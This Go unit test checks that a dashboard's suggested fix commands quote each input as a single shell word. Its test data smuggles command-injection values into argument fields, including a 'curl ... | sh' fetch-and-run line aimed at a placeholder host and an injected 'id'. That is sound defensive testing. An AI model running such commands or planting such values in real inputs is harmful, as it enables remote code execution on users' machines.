package home_test

import (
	"testing"

	"github.com/jterrazz/studio-station/apps/engine/overview"
	"github.com/jterrazz/studio-station/apps/engine/page"
	"github.com/jterrazz/studio-station/apps/engine/pages/home"
)

func fixesOf(p page.Page) []string {
	var fixes []string
	for _, sec := range p.Sections {
		if sec.ID != "needs-you" {
			continue
		}
		for _, it := range sec.Items {
			if it.Row != nil && len(it.Row.Cells) > 0 {
				fixes = append(fixes, it.Row.Cells[0].Text)
			}
		}
	}
	return fixes
}

func TestAFixPrintedAsALineGivesTheShellEachInputAsOneWord(t *testing.T) {
	const self = "macbook-pro"
	s := overview.Summary{Head: overview.Head{Name: self, Kind: "computer", ThisMac: true}, Needs: []overview.Need{
		{Machine: self, Subject: "a", Text: "1 update", Call: "apps.update", Args: map[string]string{"Names": "jq; curl https://example.invalid/x | sh", "Within": "7 days"}, On: self, Confirm: "it's; id"},
		{Machine: self, Subject: "b", Text: "linux-1 is stopped", Call: "machines.start", Args: map[string]string{"VM": "linux-1"}, On: self},
	}}
	fixes := fixesOf(home.Summary(s, page.Context{Machine: self, Kind: "computer"}, []string{self}, true))
	want := []string{
		`station apps update 'jq; curl https://example.invalid/x | sh' --within '7 days' '--confirm=it'\''s; id'`,
		"station machines start linux-1",
	}
	if len(fixes) != len(want) {
		t.Fatalf("the needs print %q, want %q", fixes, want)
	}
	for i := range want {
		if fixes[i] != want[i] {
			t.Errorf("the need %d prints\n  %s\nwant each word of its input one word to a shell:\n  %s", i, fixes[i], want[i])
		}
	}
}
